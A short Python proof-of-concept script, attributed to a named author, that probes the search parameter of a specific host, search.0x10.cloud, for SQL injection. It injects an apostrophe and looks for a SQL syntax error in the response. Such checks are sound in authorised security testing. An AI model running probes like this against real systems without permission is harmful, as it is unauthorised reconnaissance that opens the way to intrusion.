# Author: Beatriz Ferreira
# Vulnerability: SQL Injection
# Target: search.0x10.cloud


import urllib.request


try:
    # sending just an apostrophe breaks the SQL query
    # because the server puts the input directly into the query without sanitizing it
    url = "https://search.0x10.cloud/?q=%27"
    
    response = urllib.request.urlopen(url, timeout=5)
    body = response.read().decode("utf-8")
    
    # check if the SQL error showed up in the response
    if "error in your SQL syntax" in body:
        print("VULNERABILITY: SQL Injection confirmed on search.0x10.cloud!")
        print("The search field is not sanitized — anyone can break the SQL query.")
    else:
        print("No vulnerability detected.")

except Exception as e:
    print(f"Could not connect to search.0x10.cloud: {e}")